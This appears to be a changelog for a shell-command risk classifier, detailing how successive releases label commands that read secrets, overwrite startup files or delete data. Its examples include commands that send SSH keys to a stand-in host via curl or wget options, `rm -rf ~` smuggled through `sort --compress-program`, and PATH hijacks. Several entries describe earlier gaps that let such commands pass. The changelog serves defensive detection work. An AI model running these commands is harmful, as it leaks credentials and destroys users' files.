  its text stay `safe`
  ([#371](https://github.com/camiloazula/milo-guards/issues/371)). No everyday
  answer moves.

## 0.3.17 (2026-12-04)

A patch release. What the shell guard answers changes, and what a caller
compiles against does not: the files curl takes cookies from (`-b`) and wget
takes cookies, a key or a certificate from are read as the files they read, a
secret among them `read_secret`. Of the 2,934 everyday answers, 2,908 are
`safe`, as in 0.3.16, and none moved.

- `milo-guards-shell`: curl's `-b` (`--cookie`) reads a file when its value has
  no `=`, and is judged as a read of it: `curl --cookie ~/.ssh/id_rsa
  https://x.example` is `read_secret`, `reads your SSH keys`, as is `-b
  ~/.aws/credentials`, `--cookie=FILE`, `-bFILE` and a cluster that ends in
  `-b FILE`; `curl -b 'a=b' URL`, `curl -b cookies.txt URL` in the workspace and
  `curl -b - URL` stay `safe`
  ([#375](https://github.com/camiloazula/milo-guards/issues/375)). No everyday
  answer moves.
- `milo-guards-shell`: the files wget reads cookies, a key and a certificate
  from are judged as aria2c's are, as a read of them: `wget
  --private-key=~/.ssh/id_rsa https://x.example`, `--load-cookies ~/.netrc` and
  `--certificate ~/.ssh/id_rsa` are `read_secret`, `reads your SSH keys`, also
  by a start of the option's name; `--private-key-type PEM`,
  `--certificate-type PEM`, `--ca-certificate`, `--crl-file` and a file in the
  workspace stay `safe`
  ([#366](https://github.com/camiloazula/milo-guards/issues/366)). No everyday
  answer moves.

## 0.3.16 (2026-12-03)

A patch release. What the shell guard answers changes, and what a caller
compiles against does not: `s3cmd sync` from a bucket into a local folder is
judged as a write where it lands, as `s3cmd get` is. Of the 2,934 everyday
answers, 2,908 are `safe`, as in 0.3.15, and none moved.

- `milo-guards-shell`: `s3cmd sync` from a bucket into a local folder writes
  that folder, as `s3cmd get` does, and is judged where the last operand
  lands: `s3cmd sync s3://b/ ~/.ssh/` is `overwrite`, `writes to your SSH
  keys`, with an option before, between or after the operands and with
  `--delete-removed`, and a destination only known when it runs is `writes to
  a file only known when it runs`; `s3cmd sync ./out s3://b/`, a copy between
  two buckets and `s3cmd sync s3://b/ ./out` inside the workspace stay `safe`
  ([#387](https://github.com/camiloazula/milo-guards/issues/387)). No everyday
  answer moves.

## 0.3.15 (2026-12-03)

A patch release. What the shell guard answers changes, and what a caller
compiles against does not: a value joined to its option, to a word only known
when it runs, is judged as the same value in the next word is, for every
reader of options that run a program or write a file, in POSIX, PowerShell
and cmd. Of the 2,934 everyday answers, 2,908 are `safe`, as in 0.3.14, and
none moved.

- `milo-guards-shell`: a value joined to its option, with `=` to a long name or
  to the letter of a short one, to a word only known when it runs, was skipped
  by the readers of a few options, and is now judged as the same value in the
  next word is: `sort --output=$X x` and `sort -o$X x` are `overwrite`,
  `writes to a file only known when it runs`, `git grep -O$X foo` and
  `--open-files-in-pager=$X` are `unknown`, `runs a command only known when it
  runs`, `fd --exec=$X pattern`, `--exec-batch=$X`, `-x$X` and `-X$X` are
  `unknown`, `runs a program only known when it runs`, and `git clone
  --config=core.sshCommand=$X url` and `-ccore.sshCommand=$X` are `unknown`,
  `gives git config only known when it runs`. The other options whose file is
  written are `overwrite` the same way (`git archive --output=$X`, `git
  format-patch -o$X`, `git diff --output=$X`, `git config --file=$X`, `git
  clone --separate-git-dir=$X`, `az storage blob download --file=$X`, `gh
  release download -D$X`, `http -o$X`, `csplit -f$X` and `--prefix=$X`, `ssh
  -E$X`, `-oUserKnownHostsFile=$X`), `install --strip-program=$X` is
  `unknown` as it is with its next word, and so are the configuration files
  `ssh -F$X`, `-oInclude=$X`, `scp -F$X` and `sftp -F$X` give OpenSSH's
  programs (`takes options from a file the guard does not read`): a word only
  known when it runs that starts as an option is one, not the host. A word
  quoted whole in PowerShell or cmd (`"--output=$env:X"`, `"-O%X%"`) is read as
  the same word unquoted, and a quote that closes before the value
  (`sort '-o'$X`) is no part of the value the finding names. A letter after
  one that takes a value of its own is that value's, which the readers of
  `az storage blob download`, `gh run download`, `git format-patch`, `git
  clone` and `git grep` did not all know: `az storage blob download
  -ndata$X -f out.bin` and `git format-patch -Sfoo$X -1` are `safe`. `git
  grep` reads its options up to the first word that is not one, and skips the
  value of an option that takes the next word, as git does (`(` and `)` are
  options of it, written with no dash): `git grep -e -O$X foo` and `git grep
  foo -O$X` are `safe`, and `git grep foo -O'rm -rf ~'`, which was `delete`,
  is `safe`, since git refuses the line (an option `-O…` must come before the
  non-option arguments), while `git grep '(' -e foo ')' -O'rm -rf ~'` is
  `delete`. OpenSSH's flags that are digits (`-4`, `-6`, `-1`, `-2`, and scp's
  `-3`) start a bundle as letters do: `ssh -4F$X host` is `unknown`, `ssh
  -6E$X host` `overwrite`. An `ssh -o Include=$X host` finding names `$X`, not `$__v`
  ([#412](https://github.com/camiloazula/milo-guards/issues/412)). No everyday
  answer moves.

## 0.3.14 (2026-12-03)

A patch release. What the shell guard answers changes, and what a caller
compiles against does not: the program `sort --compress-program` runs is
judged as `tar -I`'s is, a value joined to an option that names a command is
read when it is only known when it runs, and `gsed` is read as `sed`. Of the
2,934 everyday answers, 2,908 are `safe`, as in 0.3.13, and none moved.

- `milo-guards-shell`: the program of `sort --compress-program` was not
  judged, so `sort --compress-program='rm -rf ~' x` was `safe`. `sort` runs
  the program by its name with no shell, but its value is now read as a
  command line, as `tar -I`'s is: that line is `delete`, `deletes your home
  directory`, `--compress-program 'rm -rf ~'` and a start of the name
  (`--co='rm -rf ~'`) are too, and `gzip`, `zstd -19` and a program in the
  workspace or outside it stay safe, as they are through `tar -I`. A value
  joined to its option, to a word only known when it runs, was skipped, and
  is `unknown`, `runs a command only known when it runs`, as the same value
  in the next word is: `sort --compress-program=$X`, and for the other options
  that name a command, `rg --pre=$X`, `git rebase --exec=$X` and `-x$CMD`,
  `git difftool -x$CMD`, `git clone -u$X`, `scp -S$X`, `sftp -D$X` and
  `ssh -oProxyCommand=$X`. `git send-email --to` and `--cc` are the whole
  names of options of their own, and are no longer read as the start of
  `--to-cmd` and `--cc-cmd`: `--to alice@example.com` and
  `--cc=bob@example.com` were `unreadable` and are `safe`
  ([#380](https://github.com/camiloazula/milo-guards/issues/380)). The same
  value joined to `sort --output`, `git grep -O`, `fd --exec` and `git clone
  --config` is still not read
  ([#412](https://github.com/camiloazula/milo-guards/issues/412)). No
  everyday answer moves.
- `milo-guards-shell`: `gsed`, Homebrew's GNU `sed`, is read as `sed` in a
  POSIX line, as `gtar` is read as `tar`, and was not judged: `gsed -i
  's/a/b/' ~/.bashrc` is `overwrite`, `edits a shell startup file`, `gsed
  's/x/y/e' f` is `unknown`, `runs a command the guard does not read`, and the
  files its script writes and reads, its `--in-place` and `--file` by any
  start of the name, and what it passes on in a pipeline are read as
  `sed`'s are
  ([#386](https://github.com/camiloazula/milo-guards/issues/386)). No
  everyday answer moves.

## 0.3.13 (2026-12-02)

A patch release. What the shell guard answers changes, and what a caller
compiles against does not: `setx` and `launchctl setenv`, which change the
environment the user's later sessions start with, were safe and are now
`system_settings`. Of the 2,934 everyday answers, 2,908 are `safe`, as in
0.3.12, and none moved.

- `milo-guards-shell`: `setx` and `launchctl setenv` change the environment
  the user's later sessions start with, and were `safe`. `setx` with any
  operand or option but its help is `system_settings`, `changes environment
  variables of the user's later sessions`, for every name and in cmd,
  PowerShell and a POSIX line (Git Bash runs `setx.exe`): `setx PATH
  C:\evil`, `setx FOO bar`, `setx /F x.txt`, as `reg add HKCU\Environment`
  is; `setx /M` and `setx -m`, in any case, are `changes environment
  variables for every user` (`/M` was, `-m` was safe). `setx` alone, `setx /?`,
  `setx -?` and, in a POSIX line, `setx //?` stay safe; `setx PATH x /?` is
  not help.
  `launchctl setenv NAME VALUE` and `launchctl unsetenv NAME` are
  `system_settings` with the same reason, with `sudo` or without; with no
  operand, and `launchctl getenv` and `launchctl export`, they stay safe
  ([#408](https://github.com/camiloazula/milo-guards/issues/408)). No
  everyday answer moves.

## 0.3.12 (2026-12-01)

A patch release. What the shell guard answers changes, and what a caller
compiles against does not: what fish writes with its own options, and what it
keeps for every later fish (a universal variable, a saved function or alias,
an abbreviation, `fish_add_path`, a saved prompt or theme), was safe whatever
the file, and is now judged as a write of that file, `overwrite` when it is
fish's configuration. Of the 2,934 everyday answers, 2,908 are `safe`, as in
0.3.11, and none moved.

- `milo-guards-shell`: the files fish writes with its own options are judged
  as a write, as `strace -o`'s is (#359). `fish -p FILE` (`--profile`),
  `--profile-startup FILE` and `-o FILE` (`--debug-output`), attached
  (`-pFILE`, `--profile=FILE`), in a bundle (`-ip FILE`) or by a start of the
  long name, wherever they stand before what fish runs, were safe whatever
  the file: `fish -p ~/.bashrc -c true` is now `overwrite`, `writes to a shell
  startup file`, and `fish -o /etc/passwd -c true` `overwrite`, while a file
  in the workspace (`fish -p profile.txt -c true`) stays safe.
- `milo-guards-shell`: `set` with a universal scope that sets or erases a
  variable is a write of `~/.config/fish/fish_variables`, which every later
  fish reads. `set -U fish_user_paths /tmp/evil $fish_user_paths`, `set -xU
  EDITOR vim`, `set -eU x` and `set --universal x 1`, in `fish -c '…'` and at
  the top of a line, were safe and are now `overwrite`, `writes to a shell
  startup file`; `fish -c 'set -U BUNDLE_GEMFILE /etc/Gemfile; ruby
  -rbundler/setup x.rb'` was `unknown` and is now `overwrite`. A `set -U` with
  no name, `set -Uq x`, `set -US x` and `set -Un` read and stay safe, as do
  `set -g`, `-l` and `-x` without it, and bash's own `set -- -U x`, `set -u`,
  `set -e` and `set -x`.
- `milo-guards-shell`: `funcsave NAME` is a write of
  `~/.config/fish/functions/NAME.fish` (`-d DIR` or `--directory DIR`: of
  `DIR/NAME.fish`), and so are `funced --save NAME` (`-s`) and `alias --save
  NAME …` (`-s`, `alias --save NAME=BODY`), which were safe: each is now
  `overwrite`, `writes to a shell startup file`, and `fish -c 'alias -s ll
  "ls -l"; ll'` with it. A name only known when it runs (`funcsave $name`) is
  any file of the folder. `funcsave` with no name, `funcsave -h ls`, `funcsave
  -d sub ls` (a file in the workspace) and `alias ll 'ls -l'` stay safe.
- `milo-guards-shell`: `abbr -a gs 'git status'` (`--add`, `-e`, `--erase`,
  `--rename`, and a name and an expansion with no option) is a write of
  `~/.config/fish/fish_variables`, `overwrite`, `writes to a shell startup
  file`, in `fish -c '…'` and at the top of a line: before fish 3.6 an
  abbreviation was saved as a universal variable, and the guard cannot tell
  which fish runs the line. `abbr -g -a gs 'git status'`, `abbr -l`, `abbr -s`,
  `abbr -q gs` and `abbr` stay safe. The folder is `~/.config/fish` whatever
  `XDG_CONFIG_HOME` says. `abbr foo`, a name alone, adds nothing and is safe.
- `milo-guards-shell`: `fish_add_path /tmp/evil` is a write of
  `~/.config/fish/fish_variables`, `overwrite`, `writes to a shell startup
  file`, as are `fish_add_path -U ~/.cargo/bin`, `--universal`, `-a`
  (`--append`), `-m` (`--move`) and `-v` (`--verbose`); it saves
  `fish_user_paths` as a universal variable unless a scope says otherwise.
  `fish_add_path -g x`, `-P x`, `-n x`, `-h` and `fish_add_path` with no path
  stay safe, and the last scope wins (`-U -g x` is safe, `-g -U x` is not).
  `fish_config prompt save [NAME]` is a write of
  `functions/fish_prompt.fish` and `fish_config theme save [NAME]` of
  `fish_variables`; `fish_config prompt choose`, `theme show` and `browse`
  stay safe.
- `milo-guards-shell`: fish's builtins and functions (`set -U`, `alias -s`
  and `--save`, `abbr`, `funcsave`, `funced`, `fish_add_path`, `fish_config`)
  are not read in code known to be another shell's: `zsh -c 'set -U x'`,
  `bash -c 'alias -s txt=vim'`, `sh -c`, `dash -c`, `ksh -c`, csh and tcsh
  are safe, and `fish -c` inside them is fish's again. At the top of a line
  `alias -s txt=vim` and `alias -s md=code pdf=open`, every operand a
  `NAME=BODY`, are zsh's suffix alias, which saves nothing, and are safe as
  they were in 0.3.11; `alias --save`, `alias -s ll 'ls -l'` and, in `fish -c`,
  `alias -s ll='ls -l'` are fish's save.

## 0.3.11 (2026-11-30)

A patch release. What the shell guard answers changes, and what a caller
compiles against does not: a line whose pipes are escaped, or hidden in a
here-document body the bash grammar reads as code, is counted before it is
parsed, so a line of 64 KiB that took up to 14.6 s and 9 GB in 0.3.10 takes a
few milliseconds and 3 MB. Of the 2,934 everyday answers, 2,908 are `safe`,
as in 0.3.10: a false-alarm share of 0.9 %, and no everyday answer moved.

- `milo-guards-shell`: a line whose pipes are escaped, or hidden in a
  here-document the bash grammar reads as code, is counted before it is
  parsed, as a plain pipeline is. A body of `\||` repeated (a pipeline of
  thousands of stages that ends in an error, to the bash grammar) took memory
  with the square of the line: 270 MB and 0.23 s at 16 KiB, 4 GB and several
  seconds at 64 KiB, with `cat`, `python3` or `node` reading it, and the same
  for `\;a|` and `\&a|`, with or without a here-document, and for a body
  that the grammar ends at the first line that starts with the delimiter,
  after the blanks (a space, a tab, a vertical tab, a form feed, a carriage
  return) at the start of the line, which it skips for every here-document
  and not only for `<<-` (`EOF` and a blank, a carriage return or a `;`, or
  ` EOF `, then `\||` or `a|` repeated: 4.9 s and 4.5 GB, 11 s and 9 GB, and
  14.6 s and 6.7 GB, at 64 KiB), and reads the rest of that line as code,
  where the shell reads on to the delimiter. Such a line at 64 KiB
  takes a few milliseconds and 3 MB, and is `unreadable` (`chains too many
  commands to read`, where a short one is `cannot be read in full`). Every
  answer that changes from 0.3.10, and no other: a line goes to `unreadable`
  (from safe or `cannot be read in full`) when one pipeline of it holds over
  400 pipes that a `\;` or `\&` between its stages used to end, that are
  escaped (`\||`), or that are in a here-document body the grammar reads as
  code (a body that starts with a backslash, after blank lines, and what
  follows a line that starts with the delimiter after its blanks), and when
  such a body holds over 400 open brackets or over 256 `<<` on a line, which
  a body counted as code has counted with its pipes. A line that only starts
  with the delimiter, after blanks or not, stays risky: one that was
  `unreadable` for its count, where the body before that line is not plain
  text, may now say why in another finding (`has a here-document line that
  is only near its delimiter`, or `runs a program only known when it runs`
  for a `$(` after it). A line goes from
  `unreadable` to what the grammar says of it when it was held to be one
  pipeline by an `&` after a `\|`, `\<` or `\>` (`echo a|` twenty times and
  `echo a\>&`, repeated: the `&` ends the pipeline, so it reads whole), by a
  line break after `\\` (a LaTeX row), which joins nothing, or by a comment
  that ends in a backslash. A LaTeX body that starts with a backslash is
  counted as code now, and is `unreadable` only past those counts (a row that
  starts with a `|` goes on with the pipeline before it: 150 of
  `|a|+|b \\` are)
  ([#401](https://github.com/camiloazula/milo-guards/issues/401)).

## 0.3.10 (2026-11-30)

A patch release. What the guards answer changes, and what a caller compiles
against does not: the code reader reads code of up to 16 KiB, where it read
3 KiB since 0.2.0, so the script guard judges far more real scripts act by
act, and a call whose arguments come from names of several strings costs a
bounded work, where one shape took seconds in 0.3.9. Of the 2,934 everyday
answers, 2,908 are `safe`, as in 0.3.9: a false-alarm share of 0.9 %, and no
everyday answer moved.

- `milo-guards-code`, `milo-guards-script`, `milo-guards-shell`: the code
  reader reads code of up to 16 KiB (`MAX_LEN`), where it read 3 KiB since
  0.2.0. The scan and the budget hold every costly shape found but the two
  known exceptions below, with three counts added: the names the reader works out are kept up to
  32 MiB (a name of half the code, read thousands of times, took 546 MB),
  a chain of thousands of calls is worked out once and found too deep to
  read, not again from each link (0.7 s), and the argument lists of a call
  that starts a program hold 32 Ki arguments and 256 KiB in all. In
  behaviour words, the argument lists of a call are now bounded: seven names
  of two strings among thousands of words were 128 lists of every word, and a
  shape that took 11.8 s and 1.4 GB in 0.3.9 (names of 4 KB, 3,000 bytes)
  takes milliseconds. At 16 KiB the slowest call measured took 0.14 s and the
  most memory 66 MB, on a thread of 1 MiB (`docs/design/code.md`, "The length
  limit"). The limit is 16 KiB and not 64 KiB because a name set to a long
  value and read through member chains of a few hundred links on each line
  costs 0.17 s at 24 KiB and 0.9 s at 64 KiB
  ([#402](https://github.com/camiloazula/milo-guards/issues/402)). Known
  exceptions to the bar, both as in 0.3.9 and not made worse: a here-document
  of operator characters, which the shell guard's own reading takes memory
  with the square of its length for
  ([#401](https://github.com/camiloazula/milo-guards/issues/401)), and many
  calls that start a program with arguments from names that each hold two long
  strings (0.77 s at 3 KiB,
  [#403](https://github.com/camiloazula/milo-guards/issues/403)). Of the files
  on a developer's machine, 19 % of Python, 7 % of JavaScript and 8 % of Ruby
  are longer than 16 KiB. The script guard judges code of 3 KiB to 16 KiB act
  by act where it answered `unreadable`, and the shell guard reads inline code
  that long where it answered `unknown`; longer inline code is `unknown` as
  before. Within 3 KiB what the guards answer is as before, apart from a call
  of many words with names of several strings among them (past the bound on
  its lists the names left are words only known when the code runs, `unknown`,
  where each choice was a list of its own) and the reason for a chain of
  thousands of calls, which is `nests too deeply to read` where it was `takes
  too long to read`.

## 0.3.9 (2026-11-29)

A patch release with security fixes. What the guards answer changes, and what
a caller compiles against does not: the guards read a line or a script the
same way on every system, whatever its C library classes as a space or a
letter; a character that some systems read as a space, at a place the shell's
grammar asks, makes a shell line `unknown`, and so does a name past ASCII
before `=` where a command may stand; JavaScript holding such a character
outside its strings is not read; a here-document whose end word holds a
character past ASCII is `unreadable`, and what the line does beside it is
still found; and the code reader's counts of what may cost a reading are
never fewer than what the grammar finds. Of the 2,934 everyday answers, 2,908
are `safe`, as in 0.3.8: a false-alarm share of 0.9 % (0.3 % in a POSIX
shell, none in PowerShell, 4.6 % in cmd), and no everyday answer moved.

- `milo-guards-shell`: no answer depends on how the host's C library classes
  a character. The bash and PowerShell grammars' scanners ask the library
  whether a character is a space or a letter, and the libraries disagree past
  ASCII (glibc's and Apple's C locale class no other character, musl's and
  Microsoft's class Unicode's, Microsoft's by the low 16 bits for a character
  past U+FFFF), so the same line was read one way on one host and another way
  on the next. A POSIX text (the line, and each script and piece of code in
  it) is now handed to the grammar with every character past ASCII written as
  a name's character of its length (as a character that is no name's, of its
  length, right after the letters, digits and `_` of a `$NAME`, where a shell
  ends the name), and the words are read from the text as written, so a
  letter, a name of a file, a word of another script or an emoji gets the
  answer of its ASCII twin, with no new `unknown`, and a target never shows
  what the grammar was handed. The line is `unknown`, "holds a character that
  some systems read as a space or a letter", where it holds a space or blank
  some library reads as one (Unicode's white space past ASCII, U+180E, U+200B
  to U+200D, U+2060, U+FEFF, and a character past U+FFFF whose low 16 bits are
  one of them or an ASCII white space) where a scanner may ask about it:
  outside quotes, comments and escapes, inside a substitution, a backtick or
  an expansion wherever it stands (in double quotes and an unquoted
  here-document too), in double quotes and a here-document's body right after
  an expansion or a `$`, and where a line of a here-document's body starts;
  and where a character past ASCII stands in the name of an assignment (a
  word before its first `=`, where a command's name or a prefix assignment may
  stand), which zsh reads as one where bash runs a command. What the line does
  beside it is still found. A here-document whose delimiter holds a character
  past ASCII, quoted or not, is `unreadable`, as it was: the grammar is handed
  one word for the characters of a length, so two delimiters that differ only
  there would end each other's body. What the line does beside such a
  here-document is still found, and the line is never safe. `<<` inside arithmetic, a subscript or a
  group in one is a shift and starts no here-document, so the lines after it
  are read as code. In PowerShell a character past U+FFFF is read as
  PowerShell reads it, a letter, on every host. The text is read once for
  this, so its cost grows with its length however its quotes, substitutions
  and here-documents nest.
- `milo-guards-code`, `milo-guards-shell`, `milo-guards-script`: JavaScript
  that holds a space or a blank past ASCII (Unicode's white space, U+180E,
  U+200B to U+200D, U+2060, U+FEFF, and a character past U+FFFF whose low 16
  bits are one of them or an ASCII white space) where its grammar's scanner
  may ask the host's C library about it (outside strings, templates' text,
  regular expressions and comments, and everywhere after a place the reader
  cannot tell code from them), or any character past ASCII right after a
  `?.`, or after a `.`, `in` or `instanceof` that starts a line, where the
  scanner asks of a digit or a letter, is not read, on every host: `read`
  gives an `Unread` alone, `parses` says no, `refusal` gives the reason, the
  script guard says `unreadable`, "holds a character that some systems read as
  a space or a letter", and the shell guard says `unknown` of the inline code,
  as for any code it does not read. A string, a template and a regular
  expression end where the grammar ends them (a backslash and a carriage
  return and a line feed is one escape in a string; a regular expression ends
  at a line feed and no other line break), a tag named past ASCII is JSX, and
  a hashbang is a comment after a byte-order mark, white space or comments, so
  none of them leaves code read as text. A byte-order mark that starts the
  code is read, unless an HTML-like comment follows it after white space. A letter, an identifier, an emoji or
  a word of another script anywhere else (`this.état`, `Math.π`) is read as
  its ASCII twin is. Up to four such spaces outside strings were read before;
  none is now.
- `milo-guards-code`: what the scan counts on the bytes of Python and
  JavaScript before the parse (the brackets left open, the stars after an
  operator, the `await`s before a `/`) is counted so that what once hid it
  cannot make it less than the grammar reads: a closer inside a comment
  closes only what the comment opened, a comment between an operator and its
  star is passed over, an `await` past an HTML-like comment is counted, a
  string runs past a backslash and a carriage return and a line feed, an
  HTML-like comment runs past a carriage return and ends at a line feed,
  U+2028 or U+2029, a Python format specification ends at its closing brace
  and never at a quote, and a hashbang is a comment
  after white space and comments too. The brackets counted so are bounded at
  2,000 (`MAX_RAW_DEPTH`), where code nested less than that as the grammar
  reads it is read as before; of 73,696 real files none was refused when this
  was measured (the most deeply nested counted 1,493). A test makes small code
  at random from every piece that ever misled a reading and holds that the
  counts are never fewer than those of the tree tree-sitter builds: it finds
  the readings those pieces can reach, and does not prove there is none. The
  length limit stays 3 KiB.

## 0.3.8 (2026-11-29)

A patch release with security fixes. What the guards answer changes, and what
a caller compiles against does not: `source` and `.` of a file outside the
workspace are judged as the same file given to `bash`; a variable made
read-only keeps its value, an attribute that changes a value is followed or
makes it only known when it runs, a reference makes its target only known
when it runs, the variables zip reads are followed when they are removed, a
prefix before a special builtin stays set, and `mapfile -C` runs its
callback; `sort -o`, git's commands that write a file or folder and the
downloads of `s3cmd`, `mc`, `s5cmd`, `az`, `kubectl cp`, `oc cp` and `gh`
write the file they name, an upload writing nothing local; `install
--strip-program` runs its program; and a sed script is read far enough to
find what it runs, writes and reads. Of the 2,934 everyday answers, 2,908 are
`safe`, as in 0.3.7: a false-alarm share of 0.9 % (0.3 % in a POSIX shell,
none in PowerShell, 4.6 % in cmd), and no everyday answer moved.

- `milo-guards-shell`: the script of a `sed` is split far enough to find the
  commands that run a program or write or read a file. The `e` command and the
  `e` flag of `s` are `unknown`, "runs a command the guard does not read"; `w`
  and `W` and the `w` flag of `s` write their file, judged where it lands as
  any write is; `r` and `R` read theirs, as any read is. A script a file holds
  (`-f`) and a script the guard cannot split cleanly are `unknown`.

- `milo-guards-shell`: more programs are read as writers of the file their
  line names, each judged where it lands as any write is (beyond the
  workspace, a startup file, a key folder or a protected path is `overwrite`,
  and a file in the workspace stays safe): `sort -o` (`--output`, by any start
  of its name), `git config --file`, `git clone` (the folder, and
  `--separate-git-dir`), `git archive -o`, `git format-patch -o`, `git diff
  --output` and the commands that take its options, `git bundle create`,
  `s3cmd get`, `mc cp`, `s5cmd cp`, `az storage blob download --file`,
  `kubectl cp` out of a pod and `gh release download -D` and `-O`. A copy
  into a bucket, a storage account or a pod writes no local file, but a copy
  out of a pod with an option after its pod's path judges the last word too (the
  option may take no value), and the repository's own config
  (`git config --file .git/config`) is judged by its keys as `git config --local` is. `sort --files0-from=FILE` reads the file,
  and `install --strip-program=PROG` runs the program as a command with
  arguments only known when it runs.

- `milo-guards-shell`: an assignment to a variable that was made read-only
  (`readonly`, `declare -r`, `typeset -r`, `local`) is one more value the
  variable may hold, and not the one it holds after, so a `ZIPOPT` or a
  `TF_CLI_ARGS` that was set first still counts. A variable given a `declare`
  attribute that changes its value (`-l`, `-u`, `-i`, `-A`, `-n`) holds, from
  then on, the value it is given and one more: the letters of the value in the
  case `-l` or `-u` sets, or for the others a value only known when it runs;
  a declaration word only known when it runs may be any variable and takes
  none of the values away. `unset`, `export -n`, `declare +x` and `env -u` of
  `ZIPOPT` or `ZIP` leave what `zip` reads only known when it runs, and so does
  `declare -n NAME=TARGET` of its target, and so does an assignment of a
  plain name to a variable the line declared a nameref with `declare`,
  `typeset` or `local`. A
  prefix assignment in front of a special builtin (`:`, `eval`, `export`,
  `set` and the others) stays set for the rest of the line, and the callback
  of `mapfile -C` (`readarray`) is judged as a command it runs.

- `milo-guards-shell`: `source` and `.` run the file they are given in the
  shell itself, so a file outside the workspace and every temporary folder is
  `unknown`, "runs a script outside the workspace", as `bash FILE` is, and
  one the same line writes is a script the line writes. The file may follow a
  `--`, or `-p` and the folders it is looked up in. A file in the
  workspace, a temporary file and an init script are judged as before.

## 0.3.7 (2026-11-29)

A patch release with security fixes. What the guards answer changes, and what
a caller compiles against does not: the long options of `cp`, `mv`, `ln`,
`install`, `sed`, `grep`, `diff`, `tar`, `xargs` and `curl` that name a file
or folder are read when written as the start of their names; `aria2c` is read,
with the programs its hooks run, the files it reads options from and the files
it writes in its folder; a place of this machine a copy tool names as a remote
one is the place, and more commands of the AWS command line write the file
named last; other names of Python are Python; csh and tcsh may take a `-c`
from a word that may be several, and `wget` saves where its folder names; a
container that reaches the machine with no folder to mount is `unreadable`,
builds, pods and services mount as `run` does, `docker cp` reads and writes
where its files are, `cargo` runs what its settings name, and `wget2` is read
as `wget`. A copy, move, link or install whose target folder is written as the
start of its option's name is a write into that folder, as with the option
written whole. Of the 2,934 everyday answers, 2,908 are `safe`, as in 0.3.6: a
false-alarm share of 0.9 % (0.3 % in a POSIX shell, none in PowerShell, 4.6 %
in cmd), and no everyday answer moved.

- `milo-guards-shell`: the Python for Windows that opens no console (its own
  name and its launcher's, and the macOS framework's with the version after
  it), and the builds of Python of another kind (the one without the global
  lock, a debug build of Windows or of Debian, and a version with a
  console-less suffix), are read as Python: the code they are given inline is read, and a
  script they run outside the workspace is `unknown`, as for the other names of
  Python.
- `milo-guards-shell`: `aria2c` is read as the program it is. The programs
  its hook options name (run when a download starts, stops, pauses, fails or
  completes) are judged as commands it runs, with the download's own words as
  their arguments, and one that runs a file the same line downloads or writes
  is a script the line writes. The files its configuration and input-file
  options name, and the configuration file in a folder that a variable it
  reads sets, hold options the guard does not read: they are `unknown`, and
  are read as files, as are the cookies, `netrc`, keys and certificates it is
  told to read. Its log, its saved cookies and session, the statistics of its
  servers, its DHT files and the file names it gives a torrent's files are
  judged as writes where they land, and so is the download, which a script the
  line runs afterward is judged for. A long option is read by any start of the
  name of one the guard reads, and a word that holds an option and a value
  only known when it runs is that option and value.
- `milo-guards-shell`: a place of this machine that the line of a copy tool
  names as a remote one is read as the place it is: rclone's backend for the
  local disk, and the file scheme of `gsutil` and `gcloud storage`, as the
  destination of a copy are a write where it lands, and as its source are what
  the copy reads and sends. `azcopy` is read as the other copy tools are, and
  the commands of the AWS command line that write what they get into a file
  given as their last operand (the objects of `s3api` and `mediastore-data`,
  `lambda invoke`, the export and SDK of `apigateway` and `apigatewayv2`,
  a Glacier job's output, `polly`'s speech, the answers of `bedrock-runtime`,
  `sagemaker-runtime` and `lexv2-runtime`, the media of `kinesis-video-media`
  and the asset of a `codeartifact` package) write that file, or any operand
  after the command when an option the guard does not know may have taken
  one.
- `milo-guards-shell`: a container that reaches this machine with no folder
  to mount is `unreadable`: one that is privileged, shares the processes,
  memory, names, users, control groups or network of the machine (or one of
  them with a value only known when it runs), is given a disk, the memory of
  the machine or devices, a capability over the system, or has its confinement
  turned off. The mounts and secrets of a build, of a pod's creation, of a
  service's creation and update, and of `buildah`'s `from` and `run`, are
  judged as those of a `run` are. `docker cp` (and the `podman`, `nerdctl`,
  `container` and `compose` forms) writes where it lands on this machine and
  reads what it copies into a container, so a key it copies in is read.
  `cargo` runs the programs its settings name (the compiler and its wrappers,
  the documentation tool, a target's linker and runner, the credential
  providers), given on the line or in the variables it reads for them; a file
  of settings it is given, and the folder a variable it reads sets for its
  home, hold settings the guard does not read. `wget2` is read as `wget`, with
  the statistics and TLS state files it writes, the variables of its settings
  file, and the plugins it loads, which the guard does not read.
- `milo-guards-shell`: a word after the command of csh or tcsh that may be
  several words where the line runs may hold a `-c` and its command, in
  PowerShell (a splat) and cmd (a variable) as it did in a POSIX shell, and so
  does a wildcard in a POSIX shell, which may match names that are options.
  The downloads of `wget` are saved where its folder option names, also when
  that folder is only known when it runs; an address only known when it runs,
  or the file of addresses it reads, is saved as a name only known when it
  runs, so the folder is written to; and an address with no scheme, which wget
  fetches over HTTP, or with no path, is saved as it would be.
- `milo-guards-shell`: the long options of `cp`, `mv`, `ln`, `install`, `sed`,
  `grep`, `diff`, `tar` and `xargs` that name a folder or a file they write,
  read or take their words from, and `sed`'s option to edit in place, are read
  when they are written as the start of the option's name, as `getopt_long`
  reads them: the files are judged as they are when the option is written
  whole. A start of the names of two options is neither. The long options of
  `curl` that read or send a file, or take options from one (`--config`,
  `--data`, `--data-ascii`, `--data-binary`, `--data-urlencode`, `--form`, `--header`,
  `--json`, `--upload-file` and `--variable`), are read the same way (for the curl
  that takes a start of a name), and so is a word of any of these programs
  that holds such an option and a value only known when it runs. `xargs` finds the
  command its input is handed to past a long option written as the start of
  its name, and past one whose value is optional, which takes no word of its
  own.

## 0.3.6 (2026-11-29)

A patch release with security fixes. What the guards answer changes, and what
a caller compiles against does not: a word that holds a variable, more text
and a second variable is read as the one word it is, wherever it stands; a
key's file below a folder only known when it runs is a read or a send of that
key, and so is the folder a `cd` to one leads to; curl's options that read a
file keep their marks; a value the line gives a variable is that value where a
command, a redirect's file or a `cd` expands it, split into words as the shell
splits it; and `//` before a path is a folder of the root in a POSIX line. A
line that makes more readings with values than the guard makes, by words or by
bytes, is `unknown`. Of the 2,934 everyday answers, 2,908 are `safe`, as in
0.3.5: a false-alarm share of 0.9 % (0.3 % in a POSIX shell, none in
PowerShell, 4.6 % in cmd), and no everyday answer moved.

- `milo-guards-shell`: a word that holds a variable, more text and then a
  second variable followed by more text is read as the one word it is, a path
  with a part only known when it runs, where the grammar cut it in two and the
  guard judged the first piece alone and the second as an operand of its own.
  Every command, redirect and assignment that names such a path is judged as
  a path with a part only known when it runs; its range covers all of the
  word. A command that follows an assignment's value or a redirect's file cut
  so is the command it is, with its own findings; when a redirect that
  follows holds words after its file, the first of them that is no assignment
  is the command and the rest its arguments, and an assignment among them
